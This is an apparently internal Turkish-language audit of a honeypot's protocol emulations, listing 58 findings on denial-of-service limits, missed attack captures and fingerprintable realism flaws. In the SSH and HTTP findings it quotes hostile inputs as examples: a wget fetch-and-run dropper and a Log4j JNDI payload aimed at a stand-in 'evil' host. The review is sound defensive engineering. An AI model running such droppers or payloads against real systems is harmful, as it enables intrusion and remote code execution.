# Protokol Emülasyonları İncelemesi (Yol Haritası Girdisi)

- Hazırlayan: Deniz (Honeypot Protokol Mühendisi)
- Kapsam: `backend/internal/services/{base.go,analyzer.go,tcp/*,udp/*}`, `internal/profiles/profiles.go`, ilgili config/compose dosyaları
- Dal / commit: `fix/audit-hardening` @ `e04475f`
- Yöntem: Kod okundu, satırlar elle doğrulandı. Panik ve atlatma iddiaları, depoya dosya eklemeden `go test -overlay` ile çalıştırılan geçici bir testle teyit edildi (aşağıda "doğrulandı" diye işaretli). Kod dosyalarına dokunulmadı.
- Test durumu: `go test -count=1 ./internal/services/...` ve `go vet` temiz (services ve tcp paketlerinde PASS, udp paketinde test yok).

## 1. Özet (5 satır)

1. Ortak altyapıda bağlantı ve datagram sınırı yok. Bu yüzden HTTP slowloris saldırısı, sınırsız satır okuyan SSH/Telnet/FTP ve UDP başına açılan goroutine'ler tek bir saldırganın servisi kilitlemesine yetiyor (D-01, D-03, D-13, D-19, D-21).
2. Yakalamadaki en büyük kaçaklar: SSH `exec` kanalı, `;`/`&&` komut zincirleri, Telnet/Mirai BusyBox akışı ve NTLMv2 hash'leri (SMB/RDP/WinRM/LDAP/MSSQL). Bugün bot trafiğinin büyük kısmı ya hiç kaydedilmiyor ya da yarım kaydediliyor.
3. LLMNR ve NBT-NS her isme cevap veriyor (Responder davranışı), `0.0.0.0` bind'de de 127.0.0.1 dönüyor. LAN modunda üretim istemcilerinin isim çözümlemesini bozma riski var (D-55).
4. Gerçekçilikte en zayıf halkalar: SMB2'nin her durumda 3.1.1 seçmesi ve gerekli bağlamları göndermemesi, RDP'nin her bağlantıyı NEG_FAILURE ile kesmesi, MSSQL'in ENCRYPT_NOT_SUP dönmesi. Gerçek istemciler (smbclient, mstsc/xfreerdp, ODBC 18) oturumu kuramıyor. Windows profilinde FortiGate HTTP çalışması ve sabit kodlanmış kimlikler de tutarsızlık yaratıyor.
5. memory.md'deki protokol maddelerinden FTP PASV sızıntısı, HTTP header taraması ve indirme boyut sınırı giderilmiş. SSH/Telnet kod tekrarı kısmen, ölü `HTTPProfile` alanı ise hâlâ geçerli (bkz. Bölüm 4).

Önem dağılımı: Kritik 0, Yüksek 14, Orta 28, Düşük 16. Toplam 58 bulgu.

---

## 2. Protokol Bazında Bulgular

Efor: S ≤ 1 gün, M 2-5 gün, L > 1 hafta.

### 2.1 Ortak altyapı (base.go, payload_fetch.go, analyzer.go, logger)

| ID | Önem | Dosya:satır | Açıklama | Düzeltme önerisi | Efor |
|---|---|---|---|---|---|
| D-01 | Yüksek | `services/base.go:145-179` | `acceptLoop` sınırsız sayıda bağlantı kabul ediyor. Global ya da IP başına eşzamanlı bağlantı limiti yok. Tarpit'e düşen bağlantılar da sınırsız (`base.go:237-287`). Tek IP binlerce soket ve goroutine açıp FD'leri tüketebilir. | Servis başına semafor (ör. 512) ve IP başına limit (ör. 16). Limit aşılınca bağlantıyı hemen kapatıp `conn_limited` olayı yazılsın (olay örneklenerek). Tarpit için ayrı bir tavan konsun. | S-M |
| D-02 | Orta | `services/base.go:150-157` | `Accept` hata verdiğinde (EMFILE/ENFILE) beklemeden `continue` yapılıyor. FD tükendiğinde CPU'yu %100'e çıkaran sıkı bir döngü oluşuyor. | `net/http` sunucusundaki gibi 5 ms'den 1 sn'ye üssel bekleme. | S |
| D-03 | Yüksek | `services/base.go:413-446`, `473-475` | Her UDP datagramı için yeni goroutine açılıyor; hız sınırı yok. Kaynağı sahte (spoofed) datagramlar sınırsız olay üretip DB'yi ve dashboard'u şişiriyor. Yanıtlar sahte kaynağa gidiyor (reflection). | Sabit worker havuzu, kaynak /24 başına token bucket ve global pps tavanı. Aynı (kaynak, sorgu) çiftleri için olay deduplikasyonu ve örnekleme. | M |
| D-04 | Orta | `logger/logger.go:66-77` (alan döngüsü) | Olay alanlarında uzunluk sınırı yok. SSH komutu, HTTP path/header ve 64 KB'lık MSSQL sorgusu olduğu gibi JSONB'ye yazılıyor; `summary` alanı da aynı veriyi tekrar içeriyor. | Alan başına sınır (ör. 8 KB) ve `*_truncated: true` bayrağı. Tam içerik gerekiyorsa SHA-256 ile diske yazılsın. (Logger tarafı, ilgili ekiple koordineli yapılmalı.) | S |
| D-05 | Orta | `tcp/payload_fetch.go:169-187`, `tcp/ftp.go:435` | Yakalanan dosyalar kotasız ve deduplikasyonsuz yazılıyor (5 MB × sınırsız). Döngüyle atılan `wget` ya da `STOR` diski doldurabilir. | Dosya adı olarak SHA-256 kullanılsın (dedup). Toplam kota (ör. 2 GB) ve IP başına günlük kota konsun; kota dolduğunda yalnızca metadata loglansın. | S-M |
| D-06 | Orta | `tcp/payload_fetch.go:103-105`, `109-144` | Saldırganın verdiği URL varsayılan olarak (`HONEYPOT_PAYLOAD_FETCH` set edilmemişse) honeypot'un kendi IP'sinden çekiliyor. Hız ve dedup sınırı yok. Bu, üçüncü taraflara GET proxy'si gibi kullanılabilir ve C2 sunucusuna honeypot'un canlı olduğunu bildirir. Ayrıca `curl` olsa bile UA sabit `Wget/1.21.2`. | IP başına ve URL başına hız sınırı ile kısa süreli URL dedup. İsteğe bağlı ayrı bir egress proxy. UA, emüle edilen komuta göre seçilsin. Varsayılanın kapalı olup olmayacağı ürün kararı. | M |
| D-07 | Düşük | `tcp/payload_fetch.go:234-274` | Çekme başarısız olsa bile her zaman "200 OK" ve indirme çubuğu basılıyor. `curl` çıktısı da wget formatında; `-O`/`-o` hedef adı yok sayılıyor. | Duruma göre gerçekçi hata metinleri (`Connection refused`, `404 Not Found`). Ayrı bir curl çıktı şablonu ve `-O`/`-o` desteği. | S |
| D-08 | Orta | `services/analyzer.go:40`, `63-81`, `95-101` | `AnalyzePayload` her yakalamada bağlantı handler'ı içinden senkron olarak MalwareBazaar'a gidiyor (3 sn). Önbellek yok; HTTP'deki her "exploit" isteği bir dış çağrı tetikliyor. Regex'ler her çağrıda yeniden derleniyor. | Analizi asenkron kuyruğa alın; SHA-256 sonucunu önbelleğe yazın; regex'leri paket düzeyinde derleyin. HTTP probe'ları için lookup yapılmasın (bkz. D-24). | S |
| D-09 | Düşük | `tcp/ssh.go:140-142` (ve tüm `SetProfile`'lar) | `profile` işaretçisi kilitsiz yazılıyor, handler'lar eşzamanlı okuyor (veri yarışı). | `atomic.Pointer[profiles.HoneypotProfile]`. | S |
| D-10 | Orta | `tcp/ssh.go:24-27,102-105`; `tcp/telnet.go:21-24,134-137`; `tcp/ftp.go:24-25,162-165` | `attempts` ve `virtualFiles` map'leri hiç temizlenmiyor (bellek sızıntısı). "2. denemede kabul" kuralı kalıcı: aylar sonra gelen aynı IP ilk denemede içeri giriyor ve bu tutarsızlık fark edilebilir. | TTL'li LRU (ör. 1 saat, en fazla 100k IP). IP başına sanal dosya sayısına da tavan. | S |

### 2.2 SSH (`tcp/ssh.go`, `tcp/mock_shell.go`)

| ID | Önem | Dosya:satır | Açıklama | Düzeltme önerisi | Efor |
|---|---|---|---|---|---|
| D-11 | Yüksek | `tcp/ssh.go:184-196` | Yalnızca `pty-req` ve `shell` kabul ediliyor. `exec` (ör. `ssh host 'uname -a; nproc'`) reddediliyor; botların çoğu bu yolu kullanıyor. `subsystem sftp`, `scp -t` ve `env` istekleri de reddedildiği için yükleme yakalanamıyor. | `exec` isteğinde komutu ortak mock shell'de çalıştırıp `exit-status` gönderin. `scp -t` sink modunu emüle edip dosyayı yakalayın. Basit bir SFTP yazma emülasyonu (`pkg/sftp` ile bellek içi FS) ekleyin. | M |
| D-12 | Yüksek | `tcp/ssh.go:258-263`, `tcp/telnet.go:224-229`, `tcp/payload_fetch.go:190-215` | Komut satırı yalnızca ilk boşluktan bölünüyor; `;`, `&&`, `\|\|`, `\|` ve `$(...)` işlenmiyor. Tipik dropper `cd /tmp; wget http://x/a.sh; chmod +x a.sh; ./a.sh` "cd" komutu olarak değerlendiriliyor ve wget hiç çalışmıyor. Doğrudan wget çağrısında da `;` URL'ye karışıyor (doğrulandı: dosya adı `a.sh_` oluyor, path `a.sh;` olarak çekiliyor). | Ortak mock shell'e basit bir tokenizer eklensin (tırnak, `;`, `&&`, `\|\|`, `\|`). Her alt komut ayrı çalıştırılıp ayrı loglansın. | M |
| D-13 | Yüksek | `tcp/ssh.go:154`, `239`, `277-301` | `ssh.NewServerConn` öncesinde deadline yok; handshake'i hiç bitirmeyen bağlantılar sonsuza dek açık kalıyor. Oturumda idle timeout yok. `readLine` satır uzunluğunu sınırlamıyor (sınırsız `append`). Bağlantı başına kanal sayısı da sınırsız. | Handshake için 30 sn deadline, oturum için idle (ör. 300 sn) ve mutlak süre (ör. 1 saat). Satır sınırı 4 KB, bağlantı başına en fazla 4 kanal. | S |
| D-14 | Orta | `tcp/ssh.go:81-89`, `99-126` | RSA host key her `Start`'ta yeniden üretiliyor; yeniden başlatmalarda parmak izi değişiyor. Yalnızca RSA var (OpenSSH 8.9 ed25519, ecdsa ve rsa sunar). `x/crypto/ssh` algoritma sıraları OpenSSH'tan farklı olduğu için HASSH-server ile honeypot olduğu anlaşılıyor. | Anahtarları volume'da kalıcı tutun (ed25519, ecdsa-p256, rsa-3072). `Config.KeyExchanges/Ciphers/MACs` listesini OpenSSH 8.9 sırasına göre ayarlayın. | S-M |
| D-15 | Orta | `profiles/profiles.go:103,113,121,162`; `tcp/ssh.go:209-211` | Banner `OpenSSH_8.9p1 Ubuntu-3`; gerçek 22.04 paketleri `Ubuntu-3ubuntu0.x` biçiminde. Windows karşılamasında Türkçe "Tüm hakları saklıdır." yazarken `systeminfo` en-us gösteriyor. "Last login" tarihi sabit. Hostname tutarsız: SSH `ubuntu-srv`, Telnet `localhost`, FTP `[127.0.0.1]`. Server 2019 (17763) ile gelen OpenSSH 7.7 iken banner `for_Windows_9.5`. | Kimlik bilgilerini tek bir "persona" yapısına taşıyın (hostname, OS build, dil, VM vendor, MAC, kurulum tarihi). Last login değerini dinamik yapın. | S |
| D-16 | Düşük | `tcp/ssh.go:107-115` | `login_attempt` olayında `src_port: 0` yazılıyor. Summary, kabul edilen denemede de "(Access Denied)" diyor. Publickey ve keyboard-interactive denemeleri loglanmıyor; saldırgan anahtar parmak izleri (istihbarat açısından değerli) kayboluyor. | `ConnMetadata.RemoteAddr()` üzerinden port alınsın, sonuca göre summary yazılsın. `PublicKeyCallback` reddetsin ama fingerprint'i loglasın. `KeyboardInteractiveCallback` eklensin. | S |
| D-17 | Düşük | `tcp/ssh.go:304-420` ve `tcp/telnet.go:244-353` | `executeMockCommand`, sanal dosya yönetimi ve oturum döngüsü hâlâ iki kopya halinde ve birbirinden ayrışmış durumda (`net`/`netstat` yalnızca SSH'ta var). | Bir `MockShell` tipi (I/O, persona, VFS, logger callback) çıkarıp SSH ve Telnet'in bunu kullanmasını sağlayın. D-12 ve D-18 ile birlikte yapılmalı. | M |

### 2.3 Telnet (`tcp/telnet.go`)

| ID | Önem | Dosya:satır | Açıklama | Düzeltme önerisi | Efor |
|---|---|---|---|---|---|
| D-18 | Yüksek | `tcp/telnet.go:107-132`, `293-351` | IAC müzakeresi yapılmıyor; istemci IAC baytları kullanıcı adına karışıyor. Mirai/Gafgyt akışı desteklenmiyor: `enable`, `system`, `shell`, `sh` ve `/bin/busybox ABCD` komutlarına beklenen `ABCD: applet not found` yanıtı dönmüyor. `echo -ne '\x7f\x45...' >> .x` ile parça parça binary yazan dropper'lar ve `tftp`/`ftpget` yakalanmıyor. Telnet'teki en yaygın payload sınıfı bu yüzden kaçıyor. | IAC ayrıştırıcı ekleyin (WILL/DO filtrele, parola için WILL ECHO). BusyBox applet emülasyonu ekleyin. `echo -e` ile `>`/`>>` yönlendirmesini VFS'e yazın; dosya `chmod`/çalıştırma aşamasına gelince içeriği `captured_payload` olarak kaydedin. | M |
| D-19 | Orta | `tcp/telnet.go:116`, `128`, `204-205` | `bufio.ReadString` satır sınırı koymuyor; kabukta 300 sn deadline ile tek satır yüzlerce MB'a çıkabilir. | `bufio.Reader` ve `ReadSlice` ile 4 KB satır sınırı. | S |
| D-20 | Düşük | `tcp/telnet.go:110-166`, `profiles/profiles.go:103` | Bağlantı başına tek giriş denemesi var (getty üç deneme verir). Banner `Ubuntu 22.04 LTS localhost tty1`, gerçek format `Ubuntu 22.04.3 LTS\r\nubuntu-srv login: ` şeklinde. | Bağlantı başına 3 deneme; banner persona'dan üretilsin. | S |

### 2.4 HTTP (FortiGate SSL-VPN taklidi, `tcp/http.go`)

| ID | Önem | Dosya:satır | Açıklama | Düzeltme önerisi | Efor |
|---|---|---|---|---|---|
| D-21 | Yüksek | `tcp/http.go:84-88`, `99-114` | Slowloris'e açık. Her header satırında 5 sn'lik deadline yenileniyor, header sayısı ve boyutu sınırsız, toplam istek süresi tanımlı değil. Her 4,9 sn'de bir header gönderen istemci bağlantıyı sonsuza dek tutar ve `headers` map'i büyümeye devam eder. | İstek başına mutlak deadline (ör. 10 sn), toplam header sınırı 16 KB ve en fazla 100 header. Bunun için `http.ReadRequest` ile `io.LimitReader` birlikte kullanılabilir. | S |
| D-22 | Yüksek | `tcp/http.go:376` | `url.QueryUnescape` hata verdiğinde `decodedPayload` boş string oluyor ve tüm exploit tespiti sessizce atlanıyor. İstekte tek bir geçersiz `%` olması yetiyor (doğrulandı: `.../${jndi:ldap://evil/a} 100%` girdisi `""` olarak decode ediliyor). JSP `<%` ve `%{...}` (OGNL) payload'ları bu yüzden kaçıyor. | Hata durumunda ham metni kullanın; ham ve decode edilmiş metni birlikte tarayın. Çift kodlamaya karşı decode'u iki tur deneyin. | S |
| D-23 | Orta | `tcp/http.go:116-131`, `353-363` | 8192 bayttan büyük gövde sessizce kırpılıyor (bayrak yok). `Transfer-Encoding: chunked` okunmuyor, gövde diske yazılmıyor. `Authorization: Basic` başlığı kimlik bilgisi olarak çözülmüyor. `request` olayına yalnızca UA ve Host yazılıyor; diğer header'lar adli inceleme için kayboluyor. | Chunked desteği ekleyin; gövdeyi 1 MB'a kadar okuyun, gerisini hash ile diske yazın ve `truncated` bayrağı koyun. Basic/NTLM `Authorization` ayrıştırılsın. Header'ların tamamı uzunluk sınırıyla loglansın. | S-M |
| D-24 | Orta | `tcp/http.go:384-428`, `596`, `602` | `captured_payload` sınıflaması çok gürültülü. `.env`, `.git` ve `setup` probe'ları, path'teki `"sh"` alt dizgisi (`https` dahil) ve login dışındaki her POST payload sayılıyor. Payload sekmesi ve MalwareBazaar sorguları (D-08) gereksiz yere şişiyor. `Host` header'ı taramaya dahil değil (Log4j Host üzerinden de gelebilir). | `http_probe` (tarama) ile `captured_payload`'ı (URL ya da yürütülebilir içerik taşıyan) ayırın. Kelime sınırlı eşleşme kullanın; Host header'ı da taransın. | S |
| D-25 | Orta | `tcp/http.go:478-537`, `profiles/profiles.go:107-110,141,148-151` | Gerçekçilik sorunları: (a) FortiOS web sunucusunun bilinen `Server` başlığı `Server: FortiGate` değil, Shodan'da sık görülen `xxxxxxxx-xxxxx`. (b) `/` doğrudan 200 dönüyor; gerçek cihaz `/remote/login?lang=en` adresine yönlendirir. (c) 80/8080'de düz HTTP üzerinden `Secure` çerez gönderiliyor; SSL-VPN normalde TLS 443/10443'te çalışır. (d) Windows profilinde (TTL 128, tanımlı IIS `ServerHeader`) FortiGate sayfası dönüyor. (e) CVE-2018-13379 yolu `/remote/fgt_lang` login sayfası döndürüyor. | HTTP'yi persona'ya bağlayın: Windows için IIS 10 ya da OWA, Linux için nginx. FortiGate ayrı bir "appliance" profili olsun (TLS ve Fortinet tarzı self-signed sertifika ile). Bilinen CVE yollarına gerçekçi yanıtlar ekleyin. | M |

### 2.5 FTP (`tcp/ftp.go`)

| ID | Önem | Dosya:satır | Açıklama | Düzeltme önerisi | Efor |
|---|---|---|---|---|---|
| D-26 | Yüksek | `tcp/ftp.go:297-321`; `docker-compose.yml:28-46` | PASV yanıtı `conn.LocalAddr()` değerini, yani konteynerin iç IP'sini (172.x) ve rastgele bir ephemeral portu bildiriyor. Bu portlar compose'da publish edilmediği için bridge modunda internetten gelen pasif veri bağlantısı kurulamıyor. Sonuçta `LIST/RETR/STOR`, dolayısıyla payload yakalama, fiilen çalışmıyor. | Config'den PASV port aralığı (ör. 30000-30009) ve dış adres (`HONEYPOT_LAN_IP` ya da `PASV_ADDRESS`) alınsın; aralık compose'da publish edilsin. | M |
| D-27 | Orta | `tcp/ftp.go:128-129`, `161-192` | Satır uzunluğu sınırsız (`ReadString`, 120 sn deadline her satırda yenileniyor). Tek bağlantı içinde sınırsız `USER/PASS` denemesine izin veriliyor; gerçek sunucular 3 denemeden sonra bağlantıyı keser. | 4 KB satır sınırı; 3 başarısız denemede `421` dönüp bağlantıyı kapatın. | S |
| D-28 | Orta | `tcp/ftp.go:197`, `222`, `228`, `339`; `profiles/profiles.go:113` | Windows profilinde `SYST` yanıtı `215 UNIX Type: L8` (IIS `215 Windows_NT` döner). ProFTPD banner'ı vsftpd mesajlarıyla karışık (`250 Directory successfully changed.`). Banner'da sabit `[127.0.0.1]` var. `EPSV/EPRT/APPE/STOU/MKD/DELE/NLST` desteklenmiyor. Yüklenen dosya `LIST`'te görünmüyor; Windows profilinde bile Unix `ls -l` formatı kullanılıyor. | Profil başına yanıt tablosu (ProFTPD ve IIS) oluşturun. `APPE/STOU`'yu STOR yoluna bağlayın, `EPSV`'yi destekleyin, yüklenenleri listeleyin, IIS için DOS formatında LIST üretin. | S-M |
| D-29 | Düşük | `tcp/ftp.go:73-83` | Pasif veri bağlantısının kaynak IP'si kontrol control bağlantısıyla karşılaştırılmıyor. Başka bir IP veri kanalını alıp sahte STOR içeriği enjekte edebilir (yakalama zehirlenmesi). | Kabul edilen veri bağlantısının IP'si kontrol bağlantısının IP'siyle eşleşmezse bağlantıyı kapatıp olayı loglayın. | S |

### 2.6 SMB (`tcp/smb.go`) ve NetBIOS oturum servisi (`tcp/netbios.go`)

| ID | Önem | Dosya:satır | Açıklama | Düzeltme önerisi | Efor |
|---|---|---|---|---|---|
| D-30 | Orta | `tcp/smb.go:704-713` | `parseSmb1SessionSetupIdentity` sınır kontrolü yapmıyor. `wordCount<13` olduğunda `packet[59:61]`, büyük parola uzunluklarında ise `packet[dataStart+...:]` paniğe yol açıyor (iki yol da doğrulandı). `recover` sayesinde süreç çökmüyor ama SMB1 `login_attempt` olayı kayboluyor. | `wordCount >= 13` ve uzunluk kontrolleri eklensin. Extended security (wordCount=12, NTLMSSP blob) yolu ayrıca ayrıştırılsın. Bu parser'lar için fuzz testi yazılsın. | S |
| D-31 | Yüksek | `tcp/smb.go:495-506`, `528-537` | Negotiate her zaman `0x0311` seçiyor, istemci teklif etmemiş olsa bile. `NegotiateContextCount=1` gönderilmesine rağmen context ve offset 0 (preauth integrity yok). 3.1.1'de session setup'ın imzalanması gerektiğinden smbclient ve Windows istemcileri session setup sonrasında bağlantıyı düşürüyor; gerçek bir kullanıcı ya da araç paylaşım listesine ulaşamıyor. | İstemci listesinden en yüksek ortak dialect seçilsin. Önerilen yol: 2.1 ya da 3.0.2'ye kadar destek, signing "enabled-not-required" ve guest/anonim oturumda `SESSION_FLAG_IS_GUEST`. 3.1.1 isteniyorsa preauth SHA-512 context'i ve imza eksiksiz uygulanmalı. | M-L |
| D-32 | Yüksek | `tcp/smb.go:246-256`, `858-871`; `profiles/profiles.go:176` | NTLM AUTHENTICATE mesajından yalnızca domain, kullanıcı ve workstation okunuyor. `NtChallengeResponse` (offset 20) kaydedilmediği için hashcat 5600 formatında NetNTLMv2 hash elde edilemiyor, oysa en değerli yakalama budur. Challenge profilde sabit (`0123456789abcdef`), bu da honeypot'u kolay tanınır kılıyor. | Hash'i `user::domain:challenge:NTProofStr:blob` formatında loglayın. Challenge'ı bağlantı başına rastgele üretip loglayın. Bunu ortak bir `ntlm` paketine taşıyıp RDP, WinRM, LDAP, MSSQL ve HTTP'de yeniden kullanın. | S |
| D-33 | Orta | `tcp/smb.go:289-347`, `601-605`, `607-617` | Oturum döngüsündeki sorunlar: `QUERY_DIRECTORY` hiç `STATUS_NO_MORE_FILES` dönmediği için istemci sonsuz döngüye ve olay seline giriyor. IPC$ DISK tipi olarak dönüyor (PIPE olmalı). IOCTL ve srvsvc yok, bu yüzden `smbclient -L` ve `net view` çalışmıyor. `WRITE` (0x09) payload'ı yakalanmıyor; psexec servis binary'si ve ransomware dropper'ları kaçıyor. Generic 4 baytlık yanıt çoğu komut için geçersiz. `READ` her dosya için aynı içeriği döndürüyor. | Komut başına doğru StructureSize kullanılsın. QUERY_DIRECTORY ikinci çağrıda bitirilsin. WRITE verisi FileId bazında birleştirilip `captured_payload` olarak kaydedilsin. srvsvc `NetShareEnumAll` (DCE/RPC over pipe) emüle edilsin. Dosya içeriği isme göre seçilsin. | L |
| D-34 | Orta | `tcp/smb.go:86-145`; `tcp/netbios.go:211-239` (`body[1:3]=0`, sat. 220) | Windows Server 2019'da SMB1 varsayılan olarak kapalıyken SMB1 negotiate yanıtlanıyor. `DialectIndex` her zaman 0 (`NT LM 0.12` dizini olmalı). `SMB 2.???` içeren çoklu-protokol negotiate SMB2'ye yükseltilmiyor. MS17-010 kontrol akışı (anonim session ve IPC$ üzerinden `Trans PeekNamedPipe` yanıtı `STATUS_INSUFF_SERVER_RESOURCES`) olmadığı için EternalBlue tarama ve istismar denemeleri yakalanmıyor. | Persona'ya bağlı karar verin: 2019'da yalnızca SMB2'ye yükseltme yanıtı verin. Ayrı bir "legacy" persona'da (2008 R2) MS17-010 tarayıcı akışı ve DoublePulsar trans2 payload yakalama olsun. | M |
| D-35 | Düşük | `tcp/smb.go:79`, `298`, `312`, `481-482`, `499-501` | Signing bayrağı yokken bile Signature alanı sabit 16 baytla dolu (sıfır olmalı). SessionId 0x1000, FileId 0x55aa ve TreeId 1 sabit. MaxRead/Write 64 KB (Windows 8 MB). Bunların her biri kolay parmak izi. | Signature sıfırlansın, ID'ler rastgele üretilsin, Windows değerleri kullanılsın. | S |
| D-36 | Düşük | `docker-compose.yml:41`, `config.yaml:78` | Varsayılan (LAN dışı) modda SMB 1445'te çalışıyor; `nmap` ve wormlar 445 bekliyor. DNS 1053, SSH 2222 için de durum aynı. | Varsayılan compose'da standart portlar kullanılsın ya da README'de açıkça belirtilsin (DevOps ile koordineli). | S |
| D-37 | Orta | `tcp/netbios.go:77-96`, `111-155` | 139'da Session Request (0x81) sonrasında SMB'ye devredilmiyor; tek bir frame okunup bağlantı kapatılıyor. Doğrudan SMB2 (`\xfeSMB`) negatif yanıt alıyor. `conn.Read` tam okuma garantisi vermediği halde `io.ReadFull` yerine kullanılmış. | 0x82 yanıtından sonra bağlantıyı `SMBHoneypot.handleClient` akışına devredin; okumalarda `io.ReadFull` kullanılsın. | S-M |

### 2.7 RDP (`tcp/rdp.go`)

| ID | Önem | Dosya:satır | Açıklama | Düzeltme önerisi | Efor |
|---|---|---|---|---|---|
| D-38 | Yüksek | `tcp/rdp.go:76-93` | Her bağlantıya `RDP_NEG_FAILURE (SSL_REQUIRED_BY_SERVER)` dönülüp bağlantı kapatılıyor. Gerçek 2019 `RDP_NEG_RSP` ile PROTOCOL_HYBRID seçer, ardından TLS (CN=WIN-SRV2019) ve CredSSP/NTLM gelir. Bu yüzden nmap `rdp-ntlm-info`/`rdp-enum-encryption` ile hydra/ncrack/crowbar ilerleyemiyor; yakalanan tek şey `mstshash` çerezi. Talep edilen protokoller (`requestedProtocols`) da loglanmıyor. | 1. Aşama: NEG_REQ ayrıştırılıp loglansın; NEG_RSP dönülsün ve TLS'e geçilsin. 2. Aşama: CredSSP TSRequest içinde NTLM challenge gönderilip NetNTLMv2 yakalansın (D-32 ortak paketi). Ardından bağlantı `STATUS_LOGON_FAILURE` ile kapatılsın. | L |
| D-39 | Düşük | `tcp/rdp.go:96-129` | TPKT sürüm baytı (0x03) kontrol edilmiyor. Çerez ham bayt olarak saklanıyor ve uzunluk sınırı yok (en fazla 64 KB). | Sürüm kontrolü ve çerez için 256 bayt sınırı. | S |

### 2.8 MSRPC (`tcp/rpc.go`)

| ID | Önem | Dosya:satır | Açıklama | Düzeltme önerisi | Efor |
|---|---|---|---|---|---|
| D-40 | Orta | `tcp/rpc.go:69-121` | Her isteğe `Bind_Nak (local limit exceeded)` dönülüyor. Gerçek EPM `bind_ack` döner, bu yüzden nmap `-sV` "Microsoft Windows RPC" eşleşmesi zayıflıyor. Bind isteğindeki arayüz UUID'si (EPM, DRSUAPI, MS-RPRN/PrintNightmare, IRemoteActivation, SAMR) ayrıştırılmıyor; yalnızca ilk 32 bayt hex olarak loglanıyor. Ayrıca ctx'ten bağımsız `time.Sleep` kullanılıyor. | EPM için `bind_ack` dönülsün ve `ept_lookup` boş liste ile yanıtlansın. Abstract syntax UUID ve sürümü loglanıp bilinen arayüz adlarıyla etiketlensin. | M |

### 2.9 WinRM (`tcp/winrm.go`)

| ID | Önem | Dosya:satır | Açıklama | Düzeltme önerisi | Efor |
|---|---|---|---|---|---|
| D-41 | Orta | `tcp/winrm.go:84-141` | `Authorization` başlığı (Basic ya da Negotiate/NTLM) ayrıştırılmıyor. Kimliksiz isteklere `401 + WWW-Authenticate: Negotiate, Kerberos` yerine 200/400 dönülüyor. evil-winrm ve CME brute-force kimlik bilgileri kayboluyor; SOAP gövdesi (komutlar) da loglanmıyor. | `Identify` dışındaki isteklere 401 ve Negotiate dönün. NTLM type1→type2→type3 akışıyla hash yakalayın (D-32). Basic kimlik bilgisini çözün; gövdeyi sınırlı uzunlukta loglayın. | M |
| D-42 | Düşük | `tcp/winrm.go:83-84`, `152`, `167` | `Date` başlığı `time.RFC1123` ile üretildiği için "UTC" yazıyor (HTTP "GMT" ister). İlk yanıttan sonra bağlantı kapatılıyor (NTLM akışı keep-alive gerektirir). | `http.TimeFormat` kullanın; NTLM akışı için keep-alive desteği ekleyin. | S |

### 2.10 LDAP / LDAPS (`tcp/ldap.go`, `tcp/ldaps.go`)

| ID | Önem | Dosya:satır | Açıklama | Düzeltme önerisi | Efor |
|---|---|---|---|---|---|
| D-43 | Orta | `tcp/ldap.go:184-204`, `76-89` | `readTLV` uzun-form uzunlukta int taşmasına açık: 8 bayt `0xFF` → `length=-1` → `data[10:9]` paniği (doğrulandı). Ayrıca her TCP `Read` tek bir LDAP mesajı sayılıyor; 4096 bayttan büyük, bölünmüş ya da pipeline edilmiş mesajlar bozuluyor veya sessizce atlanıyor. | Uzunluk baytları en fazla 4, `length >= 0` ve üst sınır kontrolü (ör. 1 MB). Bağlantı başına tampon tutan bir BER framer kullanılsın. Fuzz testi eklensin. | S |
| D-44 | Orta | `tcp/ldap.go:102-168`, `298-330` | RootDSE'de AD'yi tanıtan öznitelikler eksik: `namingContexts`, `supportedCapabilities` (1.2.840.113556.1.4.800 vb.), `supportedSASLMechanisms`, `domainFunctionality`, `serverName`, `configurationNamingContext`, `isGlobalCatalogReady`. Bu yüzden nmap `ldap-rootdse`/`-sV` sunucuyu AD olarak tanımlamıyor. Bind her zaman 49 dönüyor (anonim dahil), yine de bind olmadan arama verisi dönüyor; gerçek AD `000004DC ... a successful bind must be completed` hatası verir. StartTLS (0x77) yanlış tiple (0x65) yanıtlanıyor. | RootDSE tamamlansın. Anonim bind başarılı olsun, ancak bind'siz aramaya `operationsError` dönülsün. Extended response 0x78 kullanılsın. | M |
| D-45 | Orta | `tcp/ldap.go:102-127`, `260-284` | SASL bind (0xa3: GSS-SPNEGO/NTLM) kimlik bilgisi yakalanmıyor; Windows araçları büyük ölçüde bu yolu kullanır. Arama filtresi ve istenen öznitelikler loglanmadığı için BloodHound/ldapdomaindump keşif sorguları görünmüyor. | SASL NTLM akışı eklensin (D-32 ortak paketi). Filtre basit bir dizgeye çevrilsin, öznitelik listesi loglansın. | M |
| D-46 | Düşük | `tcp/ldap.go:432-440` | Sahte AD girdilerinde `cagri` hesabı var; bu ad repo geliştiricisinin adıyla örtüşüyor. Decoy verisinin operatörle ilişkilendirilmesine yol açabilir (opsec). | Jenerik bir ad kullanın ya da adı persona'dan üretin. | S |
| D-47 | Orta | `tcp/ldap.go:463-473`; `tcp/ssh.go:345` | LDAP sunucuyu DC olarak gösteriyor (`OU=Domain Controllers`, UAC 532480). Ancak Kerberos 88/464, GC 3268/3269 ve DNS SRV kayıtları yok, `systeminfo` ise "Member Server" diyor. Kerberos'suz bir DC kolay ayırt edilir. | Persona'da `role: dc \| member` alanı tanımlansın. DC ise Kerberos (Bölüm 5) ve DNS SRV eklensin; değilse LDAP kapatılsın. | M |
| D-48 | Düşük | `tcp/ldaps.go:69-89` | TLS hiç tamamlanmıyor: ClientHello okunup `handshake_failure` alert'i dönülüyor. Sertifikasız bir DC için bu davranış makul, ancak kimlik bilgisi yakalanamıyor. ClientHello'dan SNI, JA3 ya da JA4 çıkarılmıyor. | ClientHello'dan JA4 ve SNI loglansın. İsteğe bağlı olarak `tls.Listen` ve self-signed sertifikayla LDAP handler'ı yeniden kullanılsın. | M |

### 2.11 MSSQL (`tcp/mssql.go`)

| ID | Önem | Dosya:satır | Açıklama | Düzeltme önerisi | Efor |
|---|---|---|---|---|---|
| D-49 | Yüksek | `tcp/mssql.go:336-368` (sat. 364) | PRELOGIN yanıtı `ENCRYPT_NOT_SUP`. Varsayılan olarak `Encrypt=yes/mandatory` kullanan modern istemciler (ODBC Driver 18, SSMS 20+, yeni sqlcmd/go-mssqldb) bağlanmayı reddediyor. Gerçek SQL Server 2019 `ENCRYPT_OFF` döner ve self-signed sertifikayla en azından login paketini şifreler. nmap `ms-sql-info` de buna göre ayırt edebiliyor. | TDS içinde TLS (PRELOGIN paketleri içinde handshake) uygulansın: `ENCRYPT_OFF`, login paketinden sonra TLS'ten çıkış. Başlangıç için en azından `ENCRYPT_OFF` ve TLS desteği. | L |
